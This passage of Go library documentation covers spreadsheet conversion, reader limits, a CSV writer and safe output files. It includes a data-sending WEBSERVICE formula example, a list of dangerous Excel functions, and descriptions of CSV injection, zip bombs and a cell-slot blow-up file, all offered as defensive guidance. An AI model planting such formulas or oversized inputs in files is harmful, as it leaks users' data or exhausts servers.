A formula that you read from a file and write again is a live formula. Excel runs it when a user opens the new file. A formula such as `WEBSERVICE("https://example.com/?"&A1)` or `HYPERLINK(...)` can send data to a server or open a link. The reader never runs a formula, but the new file can.

Before you write formulas from a file you do not trust, check each one. Read the file with `Formulas: true` and look at `Formula`. Remove the cell when the text has a function that you do not allow. Examples are `WEBSERVICE`, `HYPERLINK`, `CALL`, `REGISTER`, `EXEC` or `DDE`, or an external reference such as `[1]Sheet1!A1`. Write `Result` as a plain value instead of the formula value to keep the result and drop the formula.

### Read files from users

A small file can make very much work and very much output. For this reason, the text, the cell slots, the output and the written cells have default limits. The size of the source and the inflated bytes have no default limit. The defaults are a last stop. A server that reads files from users must set lower values. Set the five limits together. These values pass a large valid file:

| Limit | Default | Value for a server | Set with |
|---|---|---|---|
| Size of the source | none | 50 MiB | `WithMaxSourceBytes` |
| Inflated bytes | none | 500 MiB | `WithMaxUncompressedBytes` |
| Cell text | 1 GiB | 200 MiB | `WithMaxTextBytes` |
| Cell slots | 500,000,000 | 10,000,000 | `WithMaxCells` |
| Output of a conversion to CSV or JSON | 4 GiB | 1 GiB | `MaxOutputBytes` |

```go
workbook, err := xlsx.OpenWorkbook("upload.xlsx", xlsx.WithMaxSourceBytes(50<<20), xlsx.WithMaxUncompressedBytes(500<<20), xlsx.WithMaxTextBytes(200<<20), xlsx.WithMaxCells(10_000_000))
if err != nil {
	return err
}
defer workbook.Close()

summary, err := workbook.ToCSV(output, xlsx.XlsxToCSVOptions{MaxOutputBytes: 1 << 30})
if err != nil {
	return err
}
fmt.Println(summary)
```

`CSVToXlsx` and `JSONToXlsx` have the field `MaxCells`. At the default of 500,000,000 cells, a small input can still use some minutes of CPU time. A server sets a lower value:

```go
result, err := xlsx.CSVToXlsx(request.Body, output, xlsx.CSVToXlsxOptions{MaxCells: 10_000_000})
if err != nil {
	return err
}
fmt.Println(result)
```

The values follow these rules:

- A value that you set replaces the default. It can be higher or lower.
- `math.MaxInt64` means no limit.
- A negative value is an error.
- For the options `WithMaxTextBytes`, `WithMaxTextChars` and `WithMaxCells`, 0 is a limit of 0.
- For the fields `MaxOutputBytes`, `MaxCells` and `MaxHTMLCells`, 0 means the default. A Go struct field cannot show the difference between a field that you did not set and 0.
- Past a limit, the code is `LIMIT` (`CodeLimit`). For a default limit, the message also tells you how to change it.

**Size of the JSON output.** `XlsxToJSON` writes the column names again in each object. A small file with long column names can thus make a very large JSON file. `MaxOutputBytes` stops it. For files from users, also use `Rows: xlsx.RowsAsArrays`. It writes the column names one time. The command option is `--arrays`.

```go
upload, err := os.Open("upload.xlsx")
if err != nil {
	return err
}
defer upload.Close()
_, err = xlsx.XlsxToJSON(upload, os.Stdout, xlsx.XlsxToJSONOptions{
	Rows:           xlsx.RowsAsArrays,
	MaxOutputBytes: 1 << 30,
	Open:           []xlsx.OpenOption{xlsx.WithMaxUncompressedBytes(500 << 20), xlsx.WithMaxSourceBytes(50 << 20), xlsx.WithMaxTextBytes(200 << 20), xlsx.WithMaxCells(10_000_000)},
})
if err != nil {
	return err
}
```

- A stream goes to a temporary file. The copy uses disk, not memory. `WithMaxSourceBytes` stops the copy with `CodeLimit`. The reader removes the file.
- These limits stop a zip bomb and a file that repeats one long string in many cells. They also stop a file that makes many cell slots or a very large output. See [Read options](#read-options).
- The command line has the options `--max-source-bytes`, `--max-uncompressed-bytes`, `--max-text-chars`, `--max-cells` and `--max-output-bytes`, with the same defaults. See [Command line options](#command-line-options).
- **Cell slots.** A row has one slot for each column up to its last cell, with the empty cells before it. A row with one cell in column XFD has 16,384 slots. A row without a cell counts as one slot, so blank rows count too. The time to give out a row follows the number of slots. This is true for all formats. A file of 180 KB can make hundreds of millions of slots. It has one HTML row with 17 cells of `rowspan="65534"` that cover columns 1 to 16,383, and then 20,000 rows of `<tr><td>1`. `WithMaxCells(limit)` is the hard cap. One counter adds the length of each row that a workbook gives out, across all `Rows` calls and for all formats. Past the limit, the reader stops with `CodeLimit`, and the message names `MaxCells`. Without the option, the limit is 500,000,000 slots. Set a lower value on a server that reads files from users. The command option is `--max-cells`.
- **Safety of the text formats.** The reader never opens another file and never uses the network. It has only the fixed table of the HTML standard and never reads an entity declaration, so a billion laughs file has nothing to expand. A DOCTYPE or an entity declaration causes `CodeBadXML`. The tests and the limits are in [Memory of the reader for HTML, SpreadsheetML and tab-separated text](#memory-of-the-reader-for-html-spreadsheetml-and-tab-separated-text).
- A formula that you read from a file and write again is a live formula. Check it first. See [Formulas from a file you do not trust](#formulas-from-a-file-you-do-not-trust).
- **CSV injection.** Use `EscapeFormulas` when people open the CSV in a spreadsheet program and the text comes from users. See [From .xlsx to CSV](#from-xlsx-to-csv).
- A text that starts with `=` is always text in `CSVToXlsx` and `JSONToXlsx`. A text such as `=1+1` in `WriteObjects` stays data. A map in `WriteObjects`, for example one with the key `formula`, becomes JSON text. Thus data from your users cannot put a formula into the file.

### Convert files

Four functions convert between a workbook file and CSV or JSON. A workbook file is .xlsx, .xls, .ods, an HTML table file, a SpreadsheetML 2003 file or tab-separated text. They stream. Memory does not grow with the number of rows. Each input buffer has a hard limit. A slow destination slows the source, because each function waits for `Write` before it reads more input.

```go
summary, err := xlsx.XlsxFileToCSVFile("orders.xlsx", "orders.csv", xlsx.XlsxToCSVOptions{
	ReadOptions: xlsx.ReadOptions{Sheet: xlsx.SheetByName("Orders")},
	BOM:         true,
})
if err != nil {
	return err
}
fmt.Println(summary)

summary, err = xlsx.XlsxToJSON(file, response, xlsx.XlsxToJSONOptions{Format: xlsx.FormatNDJSON})
if err != nil {
	return err
}
fmt.Println(summary)

result, err := xlsx.CSVToXlsx(request.Body, output, xlsx.CSVToXlsxOptions{SheetOverflow: xlsx.OverflowNewSheet})
if err != nil {
	return err
}
fmt.Println(result)

result, err = xlsx.JSONFileToXlsxFile("orders.json", "orders.xlsx", xlsx.JSONToXlsxOptions{})
if err != nil {
	return err
}
fmt.Println(result)
```

The signatures:

```go
func XlsxToCSV(src io.Reader, dst io.Writer, options XlsxToCSVOptions) (ConvertSummary, error)
func XlsxToJSON(src io.Reader, dst io.Writer, options XlsxToJSONOptions) (ConvertSummary, error)
func CSVToXlsx(src io.Reader, dst io.Writer, options CSVToXlsxOptions) (Result, error)
func JSONToXlsx(src io.Reader, dst io.Writer, options JSONToXlsxOptions) (Result, error)

func XlsxFileToCSVFile(srcPath, dstPath string, options XlsxToCSVOptions) (ConvertSummary, error)
func XlsxFileToJSONFile(srcPath, dstPath string, options XlsxToJSONOptions) (ConvertSummary, error)
func CSVFileToXlsxFile(srcPath, dstPath string, options CSVToXlsxOptions) (Result, error)
func JSONFileToXlsxFile(srcPath, dstPath string, options JSONToXlsxOptions) (Result, error)

func (w *Workbook) ToCSV(dst io.Writer, options XlsxToCSVOptions) (ConvertSummary, error)
func (w *Workbook) ToJSON(dst io.Writer, options XlsxToJSONOptions) (ConvertSummary, error)

func XlsToXlsx(src io.Reader, dst io.Writer, options XlsToXlsxOptions) (Result, error)
func XlsFileToXlsxFile(srcPath, dstPath string, options XlsToXlsxOptions) (Result, error)
func (w *Workbook) ToXlsx(dst io.Writer, options XlsToXlsxOptions) (Result, error)
```

`ConvertSummary` has `Rows` and `Sheet`. `Result` is the result of the writer.

- A function that reads a workbook file from an `io.Reader` copies the stream to a temporary file first, because the readers need random access. It removes the file at the end. To avoid the copy, use a path function, or open the file with `OpenWorkbook` and call `ToCSV` or `ToJSON`. Each function takes the limits in its `Open` field, also for a stream source.
- A conversion to CSV or JSON writes 4 GiB at most. Set `MaxOutputBytes` to change this limit. The function counts the bytes before they go to `dst`, so it never writes more than the limit. It writes blocks of approximately 64 KiB, so the output can stop before the limit. Past the limit, the error is a `*ReadError` with the code `CodeLimit`. With a path function, an old output file does not change. A `dst` with `CloseWithError` gets the error. Another `dst` keeps the bytes that it already has.
- `CSVToXlsx` and `JSONToXlsx` write 500,000,000 cells at most. The count includes the empty cells that fill a short row, the header rows and all sheets. The function checks a row before it builds the cells. Set `MaxCells` to change the limit. Past the limit, the error is a `*WorkbookLimitError` with the code `LIMIT`. With a path function, an old output file does not change. A `dst` with `CloseWithError` gets the error. Another `dst` can keep a part of a file that does not open.
- The functions do not close `dst`. On an error, they call `CloseWithError(err)` on `dst` when it has this method, for example an `*io.PipeWriter`. Thus the reader of the pipe gets an error, not a partial file.
- A path function opens the output file when it writes the first byte. A missing or bad input does not replace an existing output file. When an error happens after the first byte, an old file also stays. See [The output file](#the-output-file). An empty result makes an empty file. `LazyFile` (`NewLazyFile(path)`) is this output. `Close` puts the file at the path. After an error of your own code, call `CloseWithError(err)` and not `Close`, or an incomplete file replaces the old file. After a failed `Write`, `Close` returns the error, and the old file stays. You can use it with the other functions.
- **The output cannot be the input file.** When both paths are the same file, the function returns a `*ConvertError` with `ConvertBadOption` and does not change the file. It also finds a link to the file and a different spelling of the path. Write to a new file. When the new file is complete, rename it to the old name if necessary. The function can do this check only for an `*os.File` input with a `*LazyFile` output, and the path functions use these. For other readers and writers, make sure that the files are different.
- `XlsxToCSVOptions`, `XlsxToJSONOptions` and `XlsToXlsxOptions` have the field `Open []OpenOption` for `WithMaxUncompressedBytes`, `WithMaxSourceBytes`, `WithMaxTextBytes` and `WithMaxCells`.
- The functions that read a workbook accept `.xlsx`, `.xls` and `.ods` files, HTML table files, SpreadsheetML 2003 files and tab-separated text files. They find the format from the first bytes. `ReadOptions.NoTypes` gives text for HTML and tab-separated cells.

#### From .xlsx to CSV

The options are in [XlsxToCSVOptions](#xlsxtocsvoptions).

- A field has quotes when it contains the delimiter, `"`, CR or LF, or has a space at the start or at the end. A `"` becomes `""`. A number, a date or a boolean also gets quotes when its text contains the delimiter, for example a decimal point as the delimiter.
- A number has the same text as `String(number)` in JavaScript. A boolean is `TRUE` or `FALSE`. An empty cell is empty. A date is `YYYY-MM-DD` when the time is 00:00:00.000, and `YYYY-MM-DD HH:MM:SS` when it is not. Milliseconds follow (`.mmm`) only when they are not zero. The time zone is `Location` (`time.Local` by default). With `SerialDates`, a date cell gives its serial number.
- Each row has its own number of fields. The reader gives no trailing empty cells, so a row can have fewer fields than the header. To pad the rows, a function must look ahead, and memory would grow.
- A row that is missing in the file is not written. With `BlankRows` it is an empty line.
- **Use `EscapeFormulas` when people open the CSV in a spreadsheet program and the text comes from users.** A program runs a text such as `=HYPERLINK(...)` as a formula (CSV injection). It changes the text, so it is off by default. Numbers are not changed, so `-5` stays `-5`.

#### From .xlsx to JSON

The options are in [XlsxToJSONOptions](#xlsxtojsonoptions).

The keys keep the order of the header. A key such as `"2024"` does not move to the front. A date is the same text as in the CSV output. A number that JSON cannot hold (`Infinity`) causes `ConvertBadValue`. `Rows` in the summary counts the objects, without the header row.

#### From .xls to .xlsx

`XlsToXlsx` copies the values of one sheet of an `.xls` file (or any other file that `OpenWorkbook` reads) to a new `.xlsx` file, row by row. Memory does not grow with the number of rows. It copies text, numbers, true/false values and dates. A formula gives its saved result. An error value such as `#DIV/0!` becomes text. It copies no formulas, styles, merged cells, charts or other sheets. A date before 1900-03-01 and a time without a date become text, because the writer cannot store them as a date.

The options are in [XlsToXlsxOptions](#xlstoxlsxoptions).

- The new sheet has the name of the source sheet, unless you set `Writer.SheetName`. A source name that `.xlsx` cannot hold (for example an empty name) causes `CodeBadXLS` (`CodeBadXML` for an `.xlsx` or SpreadsheetML source). Set `Writer.SheetName` then.
- A row that is missing in the source stays missing, so the row numbers do not change. The new file has no XML for a missing row or for an empty cell. Its size follows the number of cells in the source. A sheet with one cell in row 65,536 does not make 65,535 padded rows. When `OverflowNewSheet` starts a new sheet, it drops the rest of the gap of skipped rows. The next row goes to the top of the new sheet. A file with a cell in row 1 and a cell in row 65,536 and `MaxRows` 2 gives 2 sheets.
- `Location` is the time zone for the read and for the write. If `ReadOptions.Location` is nil, the function uses `Writer.Location`, then `time.Local`.

#### From CSV to .xlsx

The options are in [CSVToXlsxOptions](#csvtoxlsxoptions).

- The parser follows RFC 4180: quoted fields, `""`, CR, LF and CRLF line ends, and line ends inside quotes. A character after a closing quote becomes text (`"ab"cd` is `abcd`).
- **Types.** The writer rules for `DetectNumbers` apply: a plain number such as `12`, `-0.5` or `9.99` becomes a number. These stay text, because Excel would change them: `007` (leading zeros), a number with more than 11 digits, `+5`, a number with spaces, `1e5` and `1,234`. A text of the form `YYYY-MM-DD` or `YYYY-MM-DD HH:MM[:SS[.mmm]]` becomes a date when it is a real date from 1900-03-01. Only `TRUE` and `FALSE` become booleans.
- A text that starts with `=` is always text, never a formula.
- **Encoding.** `Encoding` takes the labels of the [Text encodings](#text-encodings) table, for example `"shift_jis"`, `"windows-1251"` or `"iso-8859-2"`. A UTF-8, UTF-16LE or UTF-16BE byte order mark wins over `Encoding`, and the function removes it. UTF-16 with a byte order mark works with no `Encoding`. `"latin1"` means windows-1252, as in the reader: the byte 0x80 is the euro sign. The function drops an odd last byte of UTF-16LE input. A multi-byte character can split between two blocks of the file, and the decoder handles it. A label that the function does not know is a `*ConvertError` with the code `ConvertBadOption`.
- `Writer.FreezeRows` 0 means "not set". You cannot switch off the frozen header row with a header. Use `NoHeader`.

#### From JSON to .xlsx

The options are in [JSONToXlsxOptions](#jsontoxlsxoptions).

- The input is UTF-8. A scanner finds each top-level object by counting braces outside strings. A parser reads only that object.
- The columns come from the first object, in the order of its text. A later object with a key that the first object does not have causes `*ConvertError` with the code `ConvertUnknownKey` and the object number. Thus no value is lost without a message. When the objects differ, set `ObjectColumns`, or set `ExtraKeys` to `ExtraKeysIgnore`.
- A nested object or array becomes JSON text in its cell. The text is the same as `JSON.stringify` of the parsed value in JavaScript. It has no spaces. The keys that are whole numbers come first, in ascending order. A repeated key keeps its last value. A text that starts with `=` is always text.
- The header row is bold and frozen, as for CSV.

### Write a CSV file

`NewCSVWriter` writes a CSV file from rows that you send one by one or in batches. A row is a `[]Value`. The writer keeps no rows, so memory does not grow with the number of rows. It sends the text to the output in pieces of 64 KiB. It has the same text for each value as `XlsxToCSV`.

```go
csvFile, err := xlsx.CreateCSVFile("report.csv", xlsx.CSVWriterOptions{})
if err != nil {
	return err
}
header := []xlsx.Value{xlsx.Text("ID"), xlsx.Text("Name"), xlsx.Text("Amount")}
if err := csvFile.WriteRow(header); err != nil {
	return err
}
row := make([]xlsx.Value, 3)
for index := 1; index <= 100000; index++ {
	row[0] = xlsx.Int(int64(index))
	row[1] = xlsx.Text("Customer " + strconv.Itoa(index))
	row[2] = xlsx.Number(float64(index) * 1.5)
	if err := csvFile.WriteRow(row); err != nil {
		return err
	}
}
summary, err := csvFile.Close()
if err != nil {
	return err
}
fmt.Println(summary.Rows, summary.Bytes)
```

- `CreateCSVFile(path, options)` opens the file at once. `NewCSVWriter(output, options)` writes to an `io.Writer`, for example an HTTP response. `Close` does not close that `io.Writer`.
- `WriteRow(values)` writes one row. `WriteRows(rows)` writes the rows of a batch in order. The writer does not keep your slices, so you can fill them again after the call.
- `Close` sends the last bytes and returns a `CSVSummary` with `Rows` and `Bytes`. `Bytes` includes the byte order mark.
- After `Close`, after `Abort` and after an error, each call returns an error. An error of a write or of a value stops the writer, and the writer calls `Abort`.
- `Abort(cause)` stops the export. An old file at the path does not change. For an output with `CloseWithError`, for example an `*io.PipeWriter`, it calls `CloseWithError(cause)`, so that the reader gets an error and not a complete file. A `nil` cause gives `ErrExportStopped`. `Abort` after a successful `Close` does nothing and keeps the complete file. So you can use `defer writer.Abort(nil)` as a safety net.
- `RowCount()` is the number of rows that the writer wrote so far.
- `Abort` is safe from any goroutine. Call the other methods one at a time. See [Stop a writer and use one call at a time](#stop-a-writer-and-use-one-call-at-a-time).
- A formula value or a rich text value causes a `*ConvertError` with `ConvertBadValue`. For a formula, write the field `Result`. For rich text, write the plain text.
- The text of a value is the same as in `XlsxToCSV`. A number has the text of `String(number)` in JavaScript, and `NaN` and `Infinity` too. A boolean is `TRUE` or `FALSE`. A date is `YYYY-MM-DD`, or `YYYY-MM-DD HH:MM:SS` with `.mmm` when the milliseconds are not zero. An empty value is an empty field. A row with no values is an empty line, and a row with one empty value is `""`.
- The zero `time.Time` is the text `0001-01-01` here. In an `.xlsx` file it is an empty cell.
- A field has quotes when it contains the delimiter, `"`, CR or LF, or has a space at the start or at the end. A `"` becomes `""`.
- **Formula escape.** By default, a text that starts with `=`, `+`, `-`, `@`, a tab or a CR gets a `'` at the start (CSV injection guard). Numbers, booleans and dates do not change, so `-5` stays `-5`. Set `NoEscapeFormulas` to write the text as it is.
- A row of more than 16,384 values causes a `*ConvertError` with `ConvertTooManyFields`, and `Record` is the row number. The writer checks the length before it reads any value.

The options are in [CSVWriterOptions](#csvwriteroptions).

### Command line

The module has a command, `xlsx-tools`. It has no other dependency.

```sh
go install github.com/faber-eng/xlsx-tools-go/cmd/xlsx-tools@latest

xlsx-tools convert orders.xlsx orders.csv
xlsx-tools convert orders.csv orders.xlsx
xlsx-tools convert big.xlsx - --to ndjson | head
xlsx-tools sheets orders.xlsx
```

- `convert <input> <output>` takes the formats from the extensions. The extensions are `.xlsx`, `.xls`, `.ods`, `.ots`, `.htm`, `.html`, `.xml`, `.csv`, `.tsv` (the delimiter is a tab), `.json`, `.ndjson` and `.jsonl`. `-` is standard input or output. Then you must set `--from` or `--to`. You can convert a workbook file to CSV, JSON or .xlsx. You can convert CSV or JSON to .xlsx. A conversion from a workbook file to .xlsx copies the values of one sheet. A workbook file is .xlsx, .xls, .ods, an HTML table file or a SpreadsheetML 2003 file (.xml). It can also be tab-separated text with the name .xls. CSV to JSON is not supported: convert to .xlsx first. The command does not write .xls, HTML or XML files. It finds the format of a workbook input from its first bytes, not from its name. For a `.txt` file with tabs, use `--from xls`.
- `sheets <input>` prints one line for each sheet: the index, the name, the state and the type (`worksheet`, `chartsheet` or `other`), separated by tabs.
- `--help` and `--version`.

The options and the exit codes are in [Command line options](#command-line-options).

## Reference

### API

| Export | Kind | What it does | Link |
|---|---|---|---|
| `CreateFile`, `NewWriter` | Function | Make a writer for one `.xlsx` file. It writes HTML, rows or objects in parts. | [CreateFile and NewWriter](#createfilepath-options-and-newwriteroutput-options) |
| `Convert` | Function | Writes a small HTML string with tables to one sheet. | [Convert](#convertoutput-html-options) |
| `Escape` | Function | Escapes one value for the HTML. | [Escape](#escapetext) |
| `Value`, `Text`, `Number`, `Int`, `Bool`, `Date`, `Empty`, `Formula`, `Link`, `Image` | Type, functions | Make the values of cells and objects. | [Values](#values) |
| `ReadRows`, `ReadObjects`, `OpenWorkbook`, `OpenWorkbookReader`, `OpenWorkbookStream` | Function | Read a workbook file row by row. | [Read files](#read-files) |
| `Collect` | Function | Collects the rows or the objects of a sheet in a slice, with a limit. | [Collect a small sheet](#collect-a-small-sheet) |
| `XlsxToCSV`, `XlsxToJSON`, `CSVToXlsx`, `JSONToXlsx`, `XlsToXlsx` and the `...File...` variants | Function | Convert files with streams. | [Convert files](#convert-files) |
| `OpenTemplate`, `OpenTemplateReader`, `OpenTemplateStream`, `Template`, `TemplateOptions`, `TableArea`, `CellArea` | Type, functions | Open a template and check it. | [Templates](#templates) |
| `TemplateWriter`, `TemplateAreaWriter`, `TemplateWriterOptions`, `TemplateResult` | Type | Fill a template with rows and write the output. | [Templates](#templates) |
| `CSVWriter`, `NewCSVWriter`, `CreateCSVFile`, `CSVWriterOptions`, `CSVSummary` | Type, functions | Write a CSV file row by row. | [Write a CSV file](#write-a-csv-file) |
| `LazyFile`, `NewLazyFile` | Type, function | An output file that opens at the first byte. | [Convert files](#convert-files) |
| `ReadError`, `ConvertError`, `ImageError`, `ChartError`, `TemplateError`, `SheetRowLimitError`, `WorkbookLimitError` | Error type | The errors of the library. | [Errors](#errors) |
| `ErrNoTable`, `ErrSheetRowLimit`, `ErrExportStopped` | Error value | Errors that you test with `errors.Is`. | [Errors](#errors) |

### The output file

**Private reports: read this first.** The new file can give more people access than the old file. Access lists are the cause. On Windows, the new file gets the access list of the folder, not the list of the old file. On macOS, the library does not see access lists. On Linux, the new file does not keep the access list of the old file. If the old file has a list, only the owner can read and write the new file. If you limit who can read the report, limit the folder. Or write directly into the old file: open it with `os.Create` and pass it to `NewWriter`. A failed export then destroys the old file.

This section applies to each function that writes to a path: `CreateFile`, `CreateCSVFile`, `LazyFile`, the file conversions, `CreateFile` of a template and the command.

The library makes a temporary file in the folder of the output. At the end it renames this file over the output. Thus a failed export keeps the old file, and a half file is never at the path.

- **Disk space.** The old and the new file exist at the same time.
- **Time for each file.** When an old file exists, the library waits before the rename until the disk has the new file. Thus a power failure does not leave an empty file in place of the old one. The wait is short for one report, but a program that replaces hundreds of small files is slower. In our test, each file with 2,000 rows took approximately 42 ms, and 19 ms in v0.19.1. Your disk can be faster or slower. A path with no old file has no wait. If you do not need the old file after a failure, open the file with `os.Create` and pass it to `NewWriter`: there is no wait.
- **Mode and owner (Linux and macOS).** The new file gets the mode, the group and the owner of the old file. Only root can keep the owner of a different user. When the group or the owner cannot stay, the library makes the mode smaller, so nobody gets more access from the mode.
- **Windows.** When another program has the old file open, the library tries for 2 seconds. Then `Close` fails, and the old file stays.
- **Links.** A symbolic link stays, and the file behind it is new. The other name of a hard link keeps the old bytes.
- **Files that stay.** When somebody stops the process (`os.Exit`, Ctrl+C, a kill), a temporary file stays in the folder. Its name is `.xlsx-tools-<16 hex characters>.tmp`. The library does not remove old ones, because another process can own them. Call `Abort` in your handler for Ctrl+C.
- **Programs that watch the folder.** They see the temporary file and then a rename. They do not see a file that grows.
- **Power failure.** After a power failure, the old file can still be at the path, also when `Close` reported success. When there was no old file, the new file can be empty or incomplete.
- **Extended attributes.** The new file does not keep them.

The library checks the output when it opens it. In these cases it fails and changes nothing:

| Case | Test with `errors.Is` | What to do |
|---|---|---|
| The user cannot make a file in the folder of the output | `os.ErrPermission` | Use a different folder, or a stream. |
| The output is one file that a container mounts (Linux) | `syscall.EBUSY` | Mount its folder, or use a stream. |
| The folder has the sticky bit (such as `/tmp`), and the file belongs to a different user | `os.ErrPermission` | Use a different folder, or a stream. |
| The old file is read-only | `os.ErrPermission` | Change its mode, or use a different file. |
| The output is a link of a different user in a folder such as `/tmp` | `os.ErrPermission` | Use the path of the file. |

A device or a pipe, such as `/dev/null`, gets the bytes directly.

`CreateFile` and `CreateCSVFile` open the output at once. A template writer, `LazyFile` and a conversion open it at the first write.

### `CreateFile(path, options)` and `NewWriter(output, options)`

`CreateFile` writes to a path. An old file at the path stays until `Close` completes. See [The output file](#the-output-file).

`NewWriter` writes to an `io.Writer`, for example an `http.ResponseWriter`. `Close` does not close this writer. Close it yourself.

| Method | What it does |
|---|---|
| `WriteHeader(html string)` | Writes the header rows of the open sheet. Call it one time for each sheet, before the data rows. |
| `WriteHeaderRows(rows []Row)` | The same as `WriteHeader`, with `Row` values. |
| `WriteChunk(html string)` | Writes data rows from an HTML fragment that contains `<tr>` elements. |
| `WriteHTML(input io.Reader)` | The same as `WriteChunk`. It reads the HTML from a reader. |
| `WriteRows(rows []Row)` | Writes data rows without HTML. |
| `WriteValues(rows [][]Value)` | Writes data rows of plain values. It makes the same file as `WriteRows` with `Cell{Value: v}` cells. See [Write plain values](#write-plain-values). |
| `WriteSeq(rows iter.Seq[Row])` | Writes data rows from an iterator. |
| `AddSheet(name string, options ...SheetOption)` | Completes the open sheet and starts a new sheet. Before the first row, it gives a name to the first sheet. |
| `AddImage(source ImageSource, cell string, options ...ImageOption)` | Puts a picture with a fixed size on the open sheet. See [Pictures](#pictures). |
| `AddChart(cell string, chart Chart)` | Puts a chart with a fixed size on the open sheet. See [Charts](#charts). |
| `Close() (Result, error)` | Completes the file. Call it one time, after the last row. |
| `Abort(cause error) error` | Stops the export. An old file at the path does not change. If the output has a `CloseWithError` method, for example `*io.PipeWriter`, `Abort` calls it with `cause`. The reader then gets the error, not a complete file. Without a cause, the reader gets `ErrExportStopped`. Safe from any goroutine. See [Stop a writer and use one call at a time](#stop-a-writer-and-use-one-call-at-a-time). |
| `RowCount() int` | The number of rows in the open sheet, with the header rows. |
| `RemainingRows() int` | The number of rows that the open sheet can still hold. |

#### Stop a writer and use one call at a time

These rules are for a `Writer` and a `CSVWriter`. A template writer has the same rules, see [Call the writer in the right way](#call-the-writer-in-the-right-way).

- **One call at a time.** Call the write methods, `AddSheet`, `AddImage`, `AddChart` and `Close` from one goroutine, one at a time. The writer has no lock. Two calls from two goroutines at the same time are not safe.
- **Calls from a callback.** The iterator of `WriteSeq` or `WriteObjectSeq`, the `Logger` and `ResolveImage` run in the goroutine of the call. They can call the writer, for example `AddImage` for a row.
- **Stop.** `Abort(cause)` is safe from any goroutine and from any callback, and it never waits for a running call. When no call runs, `Abort` stops the writer and removes the temporary files. With `Async`, it first waits until the current `Write` of the output returns. When a call runs, `Abort` records the stop and returns `nil`. That call then returns a `*ReadError` with `CodeClosed`, which wraps `cause`. Each later call returns the same error, so `errors.Is(err, cause)` is true whenever the stop came. The outermost call removes the temporary files when it ends. A picture read stops at its next block.
- **The output.** `Abort` calls `CloseWithError` on an output that has this method, so a write that waits on an `*io.PipeWriter` returns. The `CloseWithError` method of your own output must be safe while its `Write` runs. For a `LazyFile`, the running call closes the output, not `Abort`. Go cannot stop a write that waits on an output with no `CloseWithError`. To stop it, close that output yourself.
- **The file.** `Abort` wins until `Close` puts the new file at the path. An old file then stays as it is. After that, `Abort` changes nothing. `Close` reports success or the error of the stop, never both.
- **A panic.** A panic that leaves a call of the writer aborts the writer. Then the panic goes on.
- **Counters.** Call `RowCount` and `RemainingRows` from the goroutine of the writer.

When a method returns an error, the writer stops the export. The next calls return an error.

`Options`:

| Field | Default | What it does |
|---|---|---|
| `SheetName` | `"Sheet1"` | The name of the first sheet. |
| `ColumnWidths` | none | The width of each column of the first sheet, in characters, from column A. For example `[]float64{8, 40}`. Each width is more than 0 and not more than 255. With this field, the writer does not calculate the widths and does not hold back rows. Columns after the last width get the Excel default width. |
| `Columns`, `FreezeRows`, `AutoFilter`, `MaxRowHeight` | none | See [Sheet layout](#sheet-layout). |
| `AutoWidth`, `MaxColumnWidth` | `AutoWidthDefault`, `50` | See [Sheet layout options](#sheet-layout-options) and [Column widths](#column-widths). |
| `WidthSampleRows` | `1000` | The number of rows that the writer uses to calculate the column widths, when you do not set `ColumnWidths`. The writer also stops holding rows at 131,072 cells or at 1,048,576 characters of text. |
| `ExpectedRows` | `0` | The number of data rows that you expect. If this number is more than the sheet limit, `NewWriter` fails before it writes data. |
| `MaxRows` | `1048576` | The maximum number of rows in each sheet. Use a smaller value to test the limit. |
| `MaxHTMLCells` | `500000000` | The most cells that the writer makes from HTML, on all sheets. 0 means the default and `math.MaxInt64` means no limit. See [HTML cell limit](#html-cell-limit). |
| `RichText` | `false` | `true`: HTML format tags make [rich text](#rich-text) in a cell. |
| `DetectNumbers` | `false` | Converts plain number text such as `1234.5` in body cells to numbers. Text with a leading zero (`007`) or more than 11 digits stays text. |
| `SheetState` | `SheetVisible` | The state of the first sheet: `SheetVisible`, `SheetHidden` or `SheetVeryHidden`. See [Hidden sheets](#hidden-sheets). The conversions refuse it. |
| `Location` | `time.Local` | The time zone for a `time.Time` value. Use `time.UTC` to keep UTC times. Date text with `Z` or an offset does not use it. |
| `Async` | `false` | `true` compresses the sheet in a second goroutine. The file is the same. See [CPU time with 2 CPUs](#cpu-time-with-2-cpus). |
| `Compression` | `CompressionDefault` | `CompressionFast` compresses all entries at the fastest deflate level. The file is larger and the CPU time is smaller. `CompressionDefault` keeps the bytes of earlier versions. Other values are an error. It works with and without pictures, with `Async`, and in the `Writer` options of the conversions. See [Compression](#compression). |
| `Logger` | none | A function that receives progress messages. The writer does not write to the console. |
| `ResolveImage` | none | A function `func(src string) (ImageSource, error)` that gives the picture for an HTML `<img src>` that is not a `data:` URI. Return `nil, nil` to skip the picture. The writer calls it one time for each different `src`. |
| `TempDir` | the system temporary folder | The folder for the temporary files of the pictures and of a file with a password. |
| `Password` | `""` | The password of the new file. An empty text means no password. See [Write a file with a password](#write-a-file-with-a-password). |
| `MaxImageBytes` | 16 MiB | The maximum size of one picture. The writer skips a bigger picture. The maximum value is 4,000,000,000. |
| `MaxImages` | `100000` | The maximum number of pictures that the writer tries to place, with the skipped pictures. More pictures stop the export. |
| `MaxImageFiles` | `10000` | The maximum number of different pictures. The maximum value is 60,000. More stop the export. |
| `MaxImageTotalBytes` | 1 GiB | The maximum total size of the different pictures. The maximum value is 4,000,000,000. More stop the export. |
| `OnImageError` | `ImageErrorSkip` | `ImageErrorSkip` skips a bad picture. `ImageErrorStop` stops the export with an `*ImageError`. |

#### `AddSheet(name, options...)`

Completes the open sheet and starts a new sheet. See [More than one sheet](#more-than-one-sheet).

| Option | What it does |
|---|---|
| `AtPosition(n)` | Sets the tab position, from 0. The default is after the last tab. |
| `WithExpectedRows(n)` | Gives the number of data rows that you expect in this sheet. |
| `WithSheetState(state)` | Sets the state of this sheet: `SheetVisible` (default), `SheetHidden` or `SheetVeryHidden`. See [Hidden sheets](#hidden-sheets). |
| `WithColumnWidths(8, 40)` | Sets the width of each column of this sheet, in characters, from column A. |
| `WithColumns`, `WithFreezeRows`, `WithAutoFilter`, `WithMaxRowHeight`, `WithAutoWidth`, `WithMaxColumnWidth`, `WithProtection`, `WithoutProtection`, `WithConditionalFormats` | Set the layout of this sheet. See [Sheet layout options](#sheet-layout-options). |

#### Sheet layout options

| Field | Default | What it does |
|---|---|---|
| `Columns` | none | Settings for each column, from column A. `Width` is the width in characters, from more than 0 to 255. `0` gives no width. `Wrap: xlsx.WrapOff` keeps the text on one line, and the text does not make the row higher. `VerticalAlign` is `"top"`, `"center"` or `"bottom"`. Another value is an error. `Locked: xlsx.LockOff` unlocks the cells of the column on a protected sheet. |
